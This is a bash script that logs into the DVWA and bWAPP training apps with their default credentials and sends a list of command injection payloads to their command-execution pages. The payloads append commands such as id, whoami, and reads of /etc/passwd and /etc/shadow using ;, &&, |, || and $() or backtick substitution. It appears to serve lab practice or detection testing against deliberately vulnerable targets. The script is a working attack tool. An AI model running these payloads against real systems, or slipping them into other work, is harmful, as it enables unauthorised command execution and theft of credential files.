#!/usr/bin/env bash
# CmdInjection — DVWA + bWAPP command injection
TARGET=${1:-192.0.2.141}

echo "[CmdInjection] === DVWA ==="
DVWA_PORT=8081
curl -s -c /tmp/dvwa_cmd.txt -b "security=low" \
  -X POST "http://$TARGET:$DVWA_PORT/dvwa/login.php" \
  -d "username=admin&password=password&Login=Login" -o /dev/null

PAYLOADS=(
  "127.0.0.1; id"
  "127.0.0.1 && cat /etc/passwd"
  "127.0.0.1 | whoami"
  "127.0.0.1; ls -la /"
  "127.0.0.1; uname -a"
  "127.0.0.1 || id"
  "; cat /etc/shadow"
  "127.0.0.1; find / -name '*.conf' 2>/dev/null | head -5"
  "\$(id)"
  "\`id\`"
)

for p in "${PAYLOADS[@]}"; do
  ENCODED=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$p" 2>/dev/null || \
            python3 -c "import urllib.parse; print(urllib.parse.quote('$p'))" 2>/dev/null)
  curl -s -b /tmp/dvwa_cmd.txt -b "security=low" -o /dev/null -w "[DVWA-cmd] → %{http_code}\n" \
    -X POST "http://$TARGET:$DVWA_PORT/dvwa/vulnerabilities/exec/" \
    --data-urlencode "ip=$p" \
    -d "Submit=Submit"
  sleep 0.3
done

echo "[CmdInjection] === bWAPP ==="
BWAPP_PORT=8082
curl -s -c /tmp/bwapp_cmd.txt -X POST "http://$TARGET:$BWAPP_PORT/login.php" \
  -d "login=bee&password=bug&security_level=0&form=submit" -o /dev/null

for p in "${PAYLOADS[@]:0:6}"; do
  curl -s -b /tmp/bwapp_cmd.txt -b "security_level=0" -o /dev/null -w "[bWAPP-cmd] → %{http_code}\n" \
    -X POST "http://$TARGET:$BWAPP_PORT/commandi.php" \
    --data-urlencode "target=$p" \
    -d "form=submit"
  sleep 0.3
done

echo "[CmdInjection] === bWAPP blind ==="
for p in "127.0.0.1; id" "localhost && whoami" "127.0.0.1 | cat /etc/passwd"; do
  curl -s -b /tmp/bwapp_cmd.txt -b "security_level=0" -o /dev/null -w "[bWAPP-blind] → %{http_code}\n" \
    -X POST "http://$TARGET:$BWAPP_PORT/commandi_blind.php" \
    --data-urlencode "target=$p" \
    -d "form=submit"
  sleep 0.3
done

echo "[CmdInjection] Complete"
